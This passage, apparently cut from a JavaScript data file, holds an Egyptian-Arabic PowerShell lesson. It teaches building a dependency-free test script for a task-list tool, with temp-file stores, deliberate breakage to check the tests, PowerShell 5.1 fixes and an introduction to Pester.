**ومفيش ملف [[task-test-*]] فاضل** لأن السكربت بيمسح الـ store المؤقت في الآخر بـ [[Remove-Item $store -Force]]. لو نسيته، كل تشغيل هيسيب ملف في [[TEMP]].

**سطر [[What if]] في النص** جاي من اختبار [[WhatIf مبيمسحش]]: الأداة اتنادت بـ [[-WhatIf]] وطبعت المعاينة. و [[| Out-Null]] اللي في الاختبار مبيخفيهوش لأن رسالة [[What if]] بتروح للشاشة مباشرة مش للـ output.

**في 5.1** السكربت مبيشتغلش أصلًا ([[Unexpected token '?']] في سطر الـ [[exit]])، وده التمرين التالت.` },
            { lvl: 'تطبيق', t: R`ضيف دالة [[Should-Throw]] واختبارين: [[done -Id 99]] لازم يرمي، وملف store تالف لازم يرمي رسالة فيها «تالف».`, done: R`الاختبارين [[ok]]. ولو شلت الـ [[throw]] من [[Complete-Task]] عن قصد، الأول بيبقى [[FAIL]] و [[$LASTEXITCODE]] بـ ١، ولما ترجّعه بيرجع [[ok]].`, sol: R`ضيف ده قبل سطر [[Remove-Item $store -Force]]:

~~~powershell
function Should-Throw {
    param([scriptblock]$Body, [string]$Like = '*')
    try { & $Body } catch {
        if ($_.Exception.Message -like $Like) { return }
        throw "رمى رسالة غلط: $($_.Exception.Message)"
    }
    throw 'كان المفروض يرمي error ومرماش'
}

Check 'done لرقم مش موجود بيرمي' {
    Should-Throw { & $tool done -Id 99 -StorePath $store } -Like '*99*'
}
Check 'store تالف بيرمي رسالة فيها تالف' {
    $bad = Join-Path ([System.IO.Path]::GetTempPath()) "task-bad-$(New-Guid).json"
    '[{"id": 1,' | Set-Content $bad -Encoding utf8
    try { Should-Throw { & $tool list -StorePath $bad } -Like '*تالف*' } finally { Remove-Item $bad }
}
~~~

~~~text الناتج (PowerShell 7.7، آخر الاختبارات)
  ok   id مش موجود بيرمي خطأ
  ok   stats بيعدّ صح
  ok   done لرقم مش موجود بيرمي
  ok   store تالف بيرمي رسالة فيها تالف

13 نجحوا، 0 فشلوا
~~~

و [[$LASTEXITCODE]] بعدها [[0]].

**إزاي [[Should-Throw]] شغالة؟** عكس [[Should-Be]]: لو الكود رمى برسالة شبه [[$Like]] يبقى تمام ونرجع. لو رمى برسالة تانية نرمي احنا «رسالة غلط». ولو **مرماش** خالص، بنوصل لآخر سطر ونرمي «كان المفروض يرمي». وأي [[throw]] من دول بيوصل لـ [[catch]] بتاع [[Check]] فيتحسب [[FAIL]].

**[[try { } finally { Remove-Item $bad }]]**: الملف التالف بيتمسح حتى لو الاختبار فشل، فمبيسيبش ملفات في [[TEMP]].

**نكسرها عن قصد:** غيّرنا في [[Complete-Task]] السطر [[if (-not $hit) { throw "..." }]] لـ [[if (-not $hit) { return }]]:

~~~text الناتج (PowerShell 7.7، من غير throw)
  FAIL id مش موجود بيرمي خطأ -> threw : expected 'True' got 'False'
  FAIL done لرقم مش موجود بيرمي -> كان المفروض يرمي error ومرماش
11 نجحوا، 2 فشلوا
~~~

و [[$LASTEXITCODE]] بقى [[1]]. **وقع اختبارين مش واحد**: الاختبار القديم [[id مش موجود بيرمي خطأ]] كان بيختبر نفس الحاجة بطريقة تانية. ولما رجّعنا الـ [[throw]] الاتنين رجعوا [[ok]].

**ملاحظة من التشغيل:** شغّلنا الاختبار مرة بـ [[*> $null]] عشان ناخد الـ exit code بس، وسطر [[What if: ...]] برضه ظهر. رسالة [[-WhatIf]] بتتكتب للشاشة مباشرة، فحتى [[*>]] مبتمسكهاش.` },
            { lvl: 'تحدي', t: R`خلي الأداة والاختبارات يشتغلوا في 5.1 كمان: [[powershell -NoProfile -File .\test-task.ps1]].`, done: R`أول مرة بيقع قبل أي اختبار بـ [[Unexpected token '?']] (الـ ternary). بعد ما تكتبها [[if]]، وتصلّح أي اختبار تاني بيقع بسبب فروق 5.1 اللي في الدرس، [[powershell -File]] و [[pwsh -File]] الاتنين بيطبعوا [[0 فشلوا]] وبيخرجوا بـ ٠.`, sol: R`**أول تشغيل في 5.1:**

~~~powershell
powershell -NoProfile -File .\test-task.ps1
~~~

~~~text الناتج (PowerShell 5.1)
At C:\Users\student\lab\test-task.ps1:68 char:19
+ exit ($fail -gt 0 ? 1 : 0)
+                   ~
Unexpected token '?' in expression or statement.
At C:\Users\student\lab\test-task.ps1:68 char:18
+ exit ($fail -gt 0 ? 1 : 0)
+                  ~
Missing closing ')' in expression.
At C:\Users\student\lab\test-task.ps1:68 char:26
+ exit ($fail -gt 0 ? 1 : 0)
+                          ~
Unexpected token ')' in expression or statement.
    + CategoryInfo          : ParserError: (:) [], ParseException
    + FullyQualifiedErrorId : UnexpectedToken
~~~

ولا اختبار اشتغل: 5.1 بيقرا الملف كله الأول (parse)، ولو لقى حاجة مش فاهمها بيرفض الملف كله. و [[$LASTEXITCODE]] بقى [[1]].

**تصليح ١: الـ ternary.**

~~~powershell
if ($fail -gt 0) { exit 1 } else { exit 0 }
~~~

~~~text الناتج (PowerShell 5.1، بعد ما شلنا الـ ternary بس)
  ok   الليستة فاضية في الأول
  ok   add بيرجّع المهمة بـ id = 1
  FAIL الـ id بيزيد -> Cannot process argument because the value of argument "Property" is not valid. Change the value of the "Property" argument and run the operation again.
  FAIL التاج الافتراضي general -> tag : expected 'general' got ''
  FAIL الفلترة بالتاج -> count : expected '1' got '0'
  FAIL done بيعلّم المهمة -> مفيش مهمة رقمها 1
  ok   -Open بيخفي الخلصانة
  FAIL WhatIf مبيمسحش -> مفيش مهمة رقمها 2
  FAIL rm بيمسح -> مفيش مهمة رقمها 2
  ok   id مش موجود بيرمي خطأ
  FAIL stats بيعدّ صح -> total/done/open : expected '1/1/0' got '1/0/1'
4 نجحوا، 7 فشلوا
~~~

**الاختبارات اشتغلت، وكشفت إن الأداة نفسها بايظة في 5.1.** أول [[add]] كتب الملف بشكل [[value]]/[[Count]] (فخ [[, $Tasks | ConvertTo-Json]] من خطوة التخزين)، وكل اللي بعده بيقرا حاجة غلط. ده بالظبط فايدة الاختبارات: الأداة كانت «شغالة» في 7، ومحدش كان هيعرف إنها مبتشتغلش في 5.1 غير لما يجرّب.

**تصليح ٢ و ٣: نفس تصليحات تمرين خطوة التخزين في [[task.ps1]]:**

~~~powershell
# في Read-Store
return @(($raw | ConvertFrom-Json))

# في Write-Store
ConvertTo-Json -InputObject $Tasks -Depth 5 | Set-Content -Path $tmp -Encoding utf8 -WhatIf:$false -Confirm:$false
~~~

~~~text الناتج (PowerShell 5.1، بعد التصليحات التلاتة)
  ok   الليستة فاضية في الأول
  ok   add بيرجّع المهمة بـ id = 1
  ok   الـ id بيزيد
  ok   التاج الافتراضي general
  ok   الفلترة بالتاج
  ok   done بيعلّم المهمة
  ok   -Open بيخفي الخلصانة
What if: Performing the operation "remove" on target "#2 second".
  ok   WhatIf مبيمسحش
  ok   rm بيمسح
  ok   id مش موجود بيرمي خطأ
  ok   stats بيعدّ صح

11 نجحوا، 0 فشلوا
~~~

و [[$LASTEXITCODE]] [[0]]. وشغّلنا نفس الملفين المتصلحين بـ [[pwsh -NoProfile -File .\test-task.ps1]]: [[11 نجحوا، 0 فشلوا]] و [[0]] برضه، لأن التصليحات التلاتة شغالة في 7 من غير أي فرق.

**الدرس:** لو أداتك لازم تشتغل في النسختين، شغّل الاختبارات في النسختين. التلات تصليحات دول كلهم كانوا مخفيين في 7.` },
          ],
          sol: R`~~~text الناتج الكامل (PowerShell 7.7، اتشغّل فعلًا)
store: C:\Users\student\lab\tmp\task-test-01a2a450-9cbd-7d42-84a8-6418809900a3.json
  ok   الليستة فاضية في الأول
  ok   add بيرجّع المهمة بـ id = 1
  ok   الـ id بيزيد
  ok   التاج الافتراضي general
  ok   الفلترة بالتاج
  ok   done بيعلّم المهمة
  ok   -Open بيخفي الخلصانة
What if: Performing the operation "remove" on target "#2 second".
  ok   WhatIf مبيمسحش
  ok   rm بيمسح
  ok   id مش موجود بيرمي خطأ
  ok   stats بيعدّ صح

11 نجحوا، 0 فشلوا
exit: 0
~~~

(فولدر [[TEMP]] في المعمل كان متوجّه لـ [[C:\Users\student\lab\tmp]]، فالمسار طلع هناك. وأول جزء من الـ GUID شبه ثابت بين التشغيلات لأن [[New-Guid]] في 7.7 بيعمل GUID مرتّب بالوقت؛ الباقي بيتغيّر.)

ولو غيّرت [[return 1]] لـ [[return 5]] في [[New-Id]] (أول مهمة تاخد رقم ٥):

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
  FAIL add بيرجّع المهمة بـ id = 1 -> id : expected '1' got '5'
  FAIL الـ id بيزيد -> id : expected '2' got '6'
  FAIL التاج الافتراضي general -> tag : expected 'general' got ''
  FAIL done بيعلّم المهمة -> مفيش مهمة رقمها 1
  FAIL -Open بيخفي الخلصانة -> count : expected '1' got '2'
  FAIL WhatIf مبيمسحش -> مفيش مهمة رقمها 2
  FAIL rm بيمسح -> مفيش مهمة رقمها 2
  FAIL stats بيعدّ صح -> total/done/open : expected '1/1/0' got '2/0/2'
3 نجحوا، 8 فشلوا
~~~

**غلطة واحدة وقّعت ٨ اختبارات.** الأول وقع لأن الرقم ٥ مش ١، والتاني لأن اللي بعدها ٦ مش ٢. والباقي وقعوا لأنهم مبنيين على إن المهام رقمها ١ و ٢: [[done -Id 1]] و [[rm -Id 2]] ملقوش مهمة، والتاج بيدوّر على [[id -eq 2]] فرجع فاضي. فالقاعدة وانت بتقرا ناتج اختبارات: **ابدأ من أول FAIL**، والباقي غالبًا نتيجة ليه. ولو عايز كل اختبار يقع لسببه بس، خلي كل واحد يجهّز الـ store بتاعه.

ولاحظ كمان سطر [[What if]] اللي ظهر في النص: ده من الأداة وهي شغالة جوه الاختبار، ومفيد لأنه بيأكد إن [[-WhatIf]] فعلًا اتنفّذت.`,
          deep: {
            why: R`من غير اختبارات، كل تعديل في الأداة بيبقى مقامرة. ومع اختبارات، بتعدّل وتشغّل سطر واحد وتعرف.

والأهم: اختبار بيقع هو اللي بيعلّمك. لما تكسر الأداة عن قصد وتشوف أنهي اختبار مسك، بتعرف اختباراتك بتغطي إيه فعلًا.`,
            how: R`**ليه [[-StorePath]] كان لازم parameter:**

~~~powershell
& $tool add 'first' -StorePath $store
~~~

الأداة بتكتب في ملف مؤقت. بياناتك الحقيقية مش بتتلمس. ده اسمه dependency injection: الاعتماد الخارجي (مكان الملف) بييجي من بره.

**[[Join-Path]] مش [[+]]:**

~~~powershell
Join-Path $PSScriptRoot 'task.ps1'
~~~

بيحط الفاصل الصح ([[\]] على ويندوز و [[/]] على لينكس)، وبيتعامل مع الفواصل المكررة.

و [[$PSScriptRoot]] فولدر السكربت نفسه، فالاختبارات بتشتغل من أي مكان.

**[[New-Guid]]** بيدّي معرّف فريد، فلو شغّلت الاختبارات مرتين في نفس اللحظة ميتعارضوش.

**[[$script:pass++]] مش [[$pass++]]:**

جوه الدالة، [[$pass++]] بتعمل نسخة محلية (درس «فخ النطاق»). [[$script:]] بتغيّر متغير السكربت الحقيقي.

**[[& $Body]]:** [[$Body]] هو [[scriptblock]]، و [[&]] بتشغّله.

**نمط [[try/catch]] كـ assertion:** أي [[throw]] جوه الـ block = الاختبار وقع. فـ [[Should-Be]] مش محتاجة ترجّع حاجة، بترمي وبس.

**[[exit ($fail -gt 0 ? 1 : 0)]]:** العامل التلاتي ([[? :]]) من PowerShell 7. في 5.1 اكتبها [[if ($fail -gt 0) { exit 1 } else { exit 0 }]]. ودي مش الحاجة الوحيدة: بعد ما شلناها في 5.1 الاختبارات اشتغلت وطلّعت [[4 نجحوا، 7 فشلوا]]، لأن الأداة نفسها محتاجة تصليحين في [[Read-Store]] و [[Write-Store]] (تالت تمرين).

والـ exit code ده بيخلي ده شغال:

~~~powershell
.\test-task.ps1 && git commit -m "..."
~~~

**وبعدين Pester:**

~~~powershell
Install-Module Pester -Scope CurrentUser -Force
~~~

ويبقى الاختبار:

~~~powershell
Describe 'task' {
    It 'adds with id 1' {
        $t = & $tool add 'first' -StorePath $store
        $t.id | Should -Be 1
    }
}
~~~

نفس الفكرة بالظبط، بس بتجميع وتقارير وmocking. ابدأ بالبسيط، وانقل لـ Pester لما تحتاج.

> ويندوز بييجي معاه Pester 3 القديم (بصيغة [[Should Be]] من غير شرطة). النسخة الجديدة 5 وما بعدها (يوم 2026-12-24 [[Save-Module Pester]] جاب 6.3.0، وصيغة [[Should -Be]] هي هي)، ومحتاجة [[Install-Module]] أو [[Save-Module]] لفولدر جنب المشروع.`,
            when: "من أول ما الأداة يبقى فيها أكتر من أمرين. وقبل أي تعديل كبير.",
            mistakes: R`تختبر على بياناتك الحقيقية. أول اختبار [[rm]] هيمسح حاجة مهمة.

وتنسى [[$script:]] فالعدّادات تفضل صفر.

وتكتب اختبار للحالة السعيدة بس. الحالات اللي بتكسر هي اللي بتستاهل: id مش موجود، ملف فاضي، صفر عناصر.

ومتنساش تمسح الملف المؤقت في الآخر.`
          },
          teach: R`## الفكرة

سكربت بيشغّل أداتك في كل حالاتها ويقولك نجحت ولا لأ. من غير أي مكتبة.

الناتج اللي تحت من تشغيل حقيقي على ويندوز 11 / PowerShell 7.7.

---

## ١. التجهيز: ملف مؤقت لكل تشغيل

~~~powershell
$tool  = Join-Path $PSScriptRoot 'task.ps1'
$store = Join-Path ([System.IO.Path]::GetTempPath()) "task-test-$(New-Guid).json"
$pass = 0; $fail = 0
~~~

| الحتة | معناها |
|---|---|
| [[$PSScriptRoot]] | فولدر سكربت الاختبار نفسه |
| [[Join-Path]] | يركّب المسار بالفاصل الصح |
| [[[System.IO.Path]::GetTempPath()]] | فولدر الملفات المؤقتة في النظام |
| [[New-Guid]] | معرّف فريد، فكل تشغيل له ملف خاص |

~~~text المسار اللي طلع (PowerShell 7.7، اتشغّل فعلًا)
C:\Users\student\lab\tmp\task-test-01a2a450-9cbd-7d42-84a8-6418809900a3.json
~~~

(في المعمل [[TEMP]] كان متوجّه لفولدر [[lab\tmp]]؛ على جهازك هيطلع تحت [[AppData\Local\Temp]].)

**وهنا بيظهر قرار الخطوة الأولى:** [[-StorePath]] كان parameter، فالاختبار بيقول للأداة «اشتغلي على الملف ده». بياناتك الحقيقية مش بتتلمس.

لو كان المسار ثابت جوه الكود، أول اختبار لـ [[rm]] كان هيمسح من مهامك الحقيقية.

---

## ٢. [[Check]]: الاختبار الواحد

~~~powershell
function Check {
    param([string]$Name, [scriptblock]$Body)
    try {
        & $Body
        $script:pass++
        Write-Host "  ok   $Name" -ForegroundColor Green
    } catch {
        $script:fail++
        Write-Host "  FAIL $Name -> $($_.Exception.Message)" -ForegroundColor Red
    }
}
~~~

### الفكرة في سطر

**لو الـ block خلص من غير [[throw]] يبقى نجح، ولو رمى يبقى وقع.**

| الحتة | معناها |
|---|---|
| [[[scriptblock]$Body]] | النوع: كتلة كود |
| [[& $Body]] | شغّل الكتلة اللي اتبعتت، في scope جديد |
| [[$script:pass++]] | زوّد عدّاد **السكربت** |
| [[catch]] | أي [[throw]] بيقع هنا |
| [[$_.Exception.Message]] | نص رسالة الخطأ بس، من غير باقي تفاصيل الـ ErrorRecord |

### ليه [[$script:pass++]] مش [[$pass++]]؟

درس «فخ النطاق»: الكتابة جوه دالة بتعمل **نسخة محلية**. [[$script:]] بتقول «العدّاد بتاع السكربت».

من غيرها، الملخص هيقول «0 نجحوا، 0 فشلوا» دايمًا.

---

## ٣. [[Should-Be]]: المقارنة

~~~powershell
function Should-Be {
    param($Actual, $Expected, [string]$What = 'value')
    if ($Actual -ne $Expected) { throw "$What : expected '$Expected' got '$Actual'" }
}
~~~

بترمي لو مش متساويين. والرسالة فيها **التلاتة**: اسم الحاجة، والمتوقع، والفعلي.

~~~text مثال رسالة
id : expected '1' got '5'
~~~

الاختبار اللي بيقول «فشل» بس مش مفيد. اللي بيقول «توقعت ١ وجالي ٥» بيحل نفسه.

---

## ٤. الاختبارات

~~~powershell
Check 'add بيرجّع المهمة بـ id = 1' {
    $t = & $tool add 'first' -Tag work -StorePath $store
    Should-Be $t.id 1 'id'
}
~~~

كل اختبار: **نادي الأداة، وقارن**. ولاحظ إننا بنقرا [[$t.id]] من الـ object اللي رجع — وده ممكن بس لأن الأداة بترجّع objects (الخطوة اللي فاتت).

~~~powershell
Check 'WhatIf مبيمسحش' {
    & $tool rm -Id 2 -StorePath $store -WhatIf | Out-Null
    Should-Be @(& $tool list -StorePath $store).Count 2 'count'
}
~~~

**اختبار إن حاجة مبتحصلش** مهم زي اختبار إنها بتحصل. ده بيأكد إن [[-WhatIf]] مش مجرد زينة.

---

## ٥. نشغّل

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
store: C:\Users\student\lab\tmp\task-test-01a2a450-9cbd-7d42-84a8-6418809900a3.json
  ok   الليستة فاضية في الأول
  ok   add بيرجّع المهمة بـ id = 1
  ok   الـ id بيزيد
  ok   التاج الافتراضي general
  ok   الفلترة بالتاج
  ok   done بيعلّم المهمة
  ok   -Open بيخفي الخلصانة
What if: Performing the operation "remove" on target "#2 second".
  ok   WhatIf مبيمسحش
  ok   rm بيمسح
  ok   id مش موجود بيرمي خطأ
  ok   stats بيعدّ صح

11 نجحوا، 0 فشلوا
~~~

### الحاجات اللي الاختبارات دي بتغطيها

| الاختبار | بيحمي من إيه |
|---|---|
| الليستة فاضية في الأول | أول تشغيل يقع |
| id = 1 ثم بيزيد | الأرقام تتكرر |
| التاج الافتراضي | القيمة الافتراضية تضيع |
| الفلترة | [[-Tag]] متشتغلش |
| [[done]] و [[-Open]] | التعديل ميتحفظش، أو [[-Open]] تعرض الخلصانة |
| [[WhatIf مبيمسحش]] | المعاينة تمسح بجد |
| [[id مش موجود]] | الأداة تسكت على مدخل غلط |
| [[stats]] | الأرقام اللي بيطلّعها متطابقش المهام اللي في الملف |

**لاحظ إن نصهم عن الحالات الوحشة.** وده المفروض.

---

## ٦. اكسر الأداة عن قصد

ودي أحسن طريقة تتأكد إن اختباراتك شغالة. غيّر في [[New-Id]]:

~~~powershell
if ($Tasks.Count -eq 0) { return 5 }    # كانت return 1
~~~

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
  FAIL add بيرجّع المهمة بـ id = 1 -> id : expected '1' got '5'
  FAIL الـ id بيزيد -> id : expected '2' got '6'
  FAIL التاج الافتراضي general -> tag : expected 'general' got ''
  FAIL done بيعلّم المهمة -> مفيش مهمة رقمها 1
  FAIL -Open بيخفي الخلصانة -> count : expected '1' got '2'
  FAIL WhatIf مبيمسحش -> مفيش مهمة رقمها 2
  FAIL rm بيمسح -> مفيش مهمة رقمها 2
  FAIL stats بيعدّ صح -> total/done/open : expected '1/1/0' got '2/0/2'
3 نجحوا، 8 فشلوا
~~~

مسك. وأول سطر بيقول بالظبط إيه اللي اتغيّر: [[expected '1' got '5']].

> **بس ليه ٨ مش ١؟** الاختبارات ورا بعض على نفس الـ store، وكلها مبنية على إن أول مهمتين رقمهم ١ و ٢. فلما الأرقام بقت ٥ و ٦، [[done -Id 1]] و [[rm -Id 2]] ملقوش حاجة، واللي بعدهم وقعوا وراهم. ده اسمه cascade: غلطة واحدة بتطلّع FAILs كتير. **اقرا أول FAIL الأول**، وصلّحه، وشغّل تاني.

---

## ٧. الـ exit code

~~~powershell
exit ($fail -gt 0 ? 1 : 0)
~~~

[[? :]] العامل التلاتي (PowerShell 7). في 5.1:

~~~powershell
if ($fail -gt 0) { exit 1 } else { exit 0 }
~~~

وده بيخلي ده ممكن:

~~~powershell
.\test-task.ps1 && git commit -m "..."
~~~

الـ commit مش هيحصل لو اختبار وقع.

---

## ٨. وبعدين Pester

اللي كتبناه هو Pester مصغّر. المكتبة الحقيقية:

~~~powershell
Install-Module Pester -Scope CurrentUser -Force
~~~

~~~powershell
Describe 'task' {
    It 'adds with id 1' {
        $t = & $tool add 'first' -StorePath $store
        $t.id | Should -Be 1
    }
}
~~~

نفس الفكرة، وبتزوّد: تجميع الاختبارات، وتقارير، و mocking، وتغطية الكود.

> ويندوز بييجي معاه **Pester 3** القديم (بصيغة [[Should Be]] من غير شرطة). النسخة الجديدة **5 وما بعدها** (يوم 2026-12-24 [[Save-Module Pester]] جاب 6.3.0) وصيغتها [[Should -Be]]، ومحتاجة [[Install-Module]]. (مسطبناهاش هنا؛ الكلام ده من دليل Pester.)

---

## المشروع خلص: اللي اتعلمناه

| الخطوة | المهارة |
|---|---|
| ١ | الكتابة الذرية، و [[,]] في الـ pipeline، و [[-StorePath]] كـ parameter |
| ٢ | فخ العنصر الواحد، و [[[pscustomobject]]]، و id مش بيتكرر |
| ٣ | [[$PSBoundParameters]] لكل نطاق، والقراية مقابل الكتابة |
| ٤ | **رجّع objects مش نصوص** |
| ٥ | رسايل خطأ فيها معلومة، و [[throw]] مقابل [[Write-Warning]] |
| ٦ | اختبارات على ملف مؤقت، و exit code |

---

## الخلاصة

- الاختبار = شغّل الأداة، قارن، عُدّ. [[try/catch]] كافية.
- **ملف مؤقت لكل تشغيل**، وده ممكن بس لأن المسار parameter.
- [[$script:]] للعدّادات جوه الدوال.
- رسالة الفشل تقول المتوقع والفعلي.
- اختبر الحالات الوحشة: صفر عناصر، id غلط، [[-WhatIf]].
- **اكسر أداتك عن قصد** عشان تتأكد إن الاختبارات بتمسك.
- [[exit]] بكود، عشان [[&&]] والـ CI يشتغلوا.`,
          lines: [
            R`[[$PSScriptRoot]] فولدر سكربت الاختبار نفسه مهما كنت واقف فين، و [[Join-Path]] بتركّب المسار بالفاصل الصح. كده الاختبار بيلاقي [[task.ps1]] اللي جنبه حتى لو شغّلته من فولدر تاني.`,
            R`[[GetTempPath()]] بيرجّع فولدر الملفات المؤقتة بتاع اليوزر، و [[New-Guid]] بيطلّع اسم مش بيتكرر، فكل تشغيل ليه ملف جديد فاضي. الأداة هتشتغل عليه بـ [[-StorePath]]، فمهامك الحقيقية متتلمسش، ومفيش اختبار بيتأثر ببقايا تشغيل قبله.`,
            R`عدّادين: كام اختبار نجح وكام فشل، بيبدأوا من صفر على مستوى السكربت. والـ [[;]] بتحط الأمرين في سطر. [[$fail]] هو اللي هيحدد كود الخروج في الآخر.`,
            R`دالة بتشغّل اختبار واحد وتطبع نتيجته. كل اختبار بيبقى [[Check 'الاسم' { الكود }]]، فإضافة اختبار جديد بقت تلات سطور.`,
            R`[[$Name]] اسم الاختبار اللي هيتطبع، و [[$Body]] كتلة كود بين [[{ }]] متتنفذش وقت النداء، بتتنفذ لما [[Check]] تقرر. نوع [[scriptblock]] بيرفض لو بعت نص بدل كتلة، برسالة [[Cannot convert]] من البداية.`,
            R`[[try]] لأن الاختبار الفاشل بيرمي error، وعايزين نمسكه ونكمّل على باقي الاختبارات بدل ما السكربت كله يقف عند أول فشل.`,
            R`[[&]] الـ call operator بيشغّل الكتلة اللي في [[$Body]] في scope جديد، فأي متغير بيتعمل جواها بيختفي بعدها والاختبارات متأثّرش على بعض. خلي بالك إن الـ [[catch]] بيمسك الـ errors اللي بتوقف بس زي [[throw]]؛ error عادي من cmdlet بيتطبع ويعدّي.`,
            R`لو وصلنا هنا يبقى الكتلة خلصت من غير [[throw]]، يعني الاختبار نجح. [[$script:]] لازمة: [[$pass++]] لوحدها جوه الدالة كانت هتعمل نسخة محلية وتزوّدها، والعدّاد الحقيقي يفضل صفر.`,
            R`بنطبع [[ok]] واسم الاختبار بالأخضر. [[Write-Host]] مش [[Write-Output]] لأن السطر ده للعين بس، ومش عايزينه يتلزق في ناتج أي حاجة.`,
            R`أي [[throw]] جوه الكتلة (من [[Should-Be]] أو من الأداة نفسها) بيوصل هنا، و [[$_]] جوه الـ [[catch]] هو الـ ErrorRecord بتاع الخطأ ده.`,
            R`بنزوّد عدّاد الفشل الحقيقي على مستوى السكربت، لنفس سبب [[$script:]] فوق.`,
            R`بنطبع [[FAIL]] واسم الاختبار وسبب الفشل بالأحمر. [[$_.Exception.Message]] نص الخطأ نفسه زي [[id : expected '1' got '2']]، و [[$( )]] لازمة عشان النقط تتقري جوه النص.`,
            R`قفلة [[try/catch]].`,
            R`قفلة [[Check]].`,
            R`دالة مقارنة صغيرة بديلة لـ [[Should -Be]] بتاعة Pester، عشان الاختبار ميحتاجش تسطّب حاجة. [[Should]] مش فعل معتمد، فـ PSScriptAnalyzer هينبّهك، وده مقبول في كود اختبار.`,
            R`اللي طلع فعلًا، واللي المفروض يطلع، واسم الحاجة اللي بنقارنها عشان رسالة الفشل تبقى مفهومة. [[$Actual]] و [[$Expected]] من غير نوع عشان نفس الدالة تقارن أرقام ونصوص.`,
            R`لو مش متساويين، [[throw]] برسالة فيها التلاتة، والـ [[catch]] في [[Check]] هيمسكها. خلي بالك: لو [[$Actual]] قايمة، [[-ne]] بتفلتر عناصرها بدل ما تقارن ([[@(1,2) -ne 1]] بترجّع [[2]])، فقارن [[.Count]] أو عنصر واحد زي الاختبارات اللي تحت.`,
            R`قفلة [[Should-Be]].`,
            R`أول اختبار: الاسم بيوصف السلوك المتوقع، والـ [[{]] بتفتح الكتلة اللي هتتبعت كـ [[$Body]].`,
            R`بننادي الأداة الحقيقية بـ [[&]] زي أي يوزر، بس [[-StorePath $store]] بيوجّهها للملف المؤقت. ولأن [[add]] بترجّع object، [[$t]] فيه المهمة نفسها.`,
            R`الملف المؤقت كان فاضي، فأول مهمة لازم رقمها [[1]]. لو [[New-Id]] باظت، الاختبار هيفشل برسالة فيها الرقم اللي طلع.`,
            R`قفلة أول اختبار.`,
            R`اختبار بيتأكد إن [[-WhatIf]] فعلًا مبيلمسش الملف، وده أخطر وعد في الأداة كلها. (فيه اختبارات قبله ضافت مهمتين، فالعدد المتوقع ٢.)`,
            R`بنطلب حذف المهمة رقم ٢ في وضع المعاينة بس. [[Out-Null]] بترمي الـ output، لأن اللي يهمنا الأثر على الملف مش الناتج؛ وسطر [[What if:]] هيفضل يظهر لأنه بيروح للشاشة مباشرة مش في الـ output.`,
            R`بنعدّ المهام بعد المعاينة. [[@( )]] حوالين النداء عشان [[.Count]] تبقى صح حتى لو رجع عنصر واحد أو مفيش. لو [[rm]] مسحت بالغلط، العدد هيطلع ١ والاختبار يفشل.`,
            R`قفلة الاختبار التاني.`,
            R`بنمسح الملف المؤقت عشان مفيش بقايا تتراكم في Temp. [[-ErrorAction SilentlyContinue]] عشان لو الملف متعملش أصلًا (مثلًا أول اختبار وقع قبل الكتابة) السطر ميطلّعش error أحمر في آخر التقرير.`,
            R`الملخص في سطر واحد. [[$pass]] و [[$fail]] هنا متغيرات السكربت اللي [[$script:]] كانت بتزوّدها، فبيطلعوا بالأرقام الحقيقية.`,
            R`[[? :]] الـ ternary: لو فيه فشل واحد على الأقل اخرج بـ [[1]]، وإلا [[0]]. كود الخروج هو اللي بيخلي [[.\test.ps1 && git push]] متكمّلش لو فيه فشل، و CI يعلّم الـ build بالأحمر. الـ ternary موجود من PowerShell 7 بس، و 5.1 بيرفض الملف كله بـ parse error؛ هناك اكتب [[if ($fail -gt 0) { exit 1 } else { exit 0 }]]. وده أول فرق بس: الأداة نفسها في 5.1 محتاجة تصليحين تانيين (تالت تمرين).`
          ]
        }
      ]
    }
]);
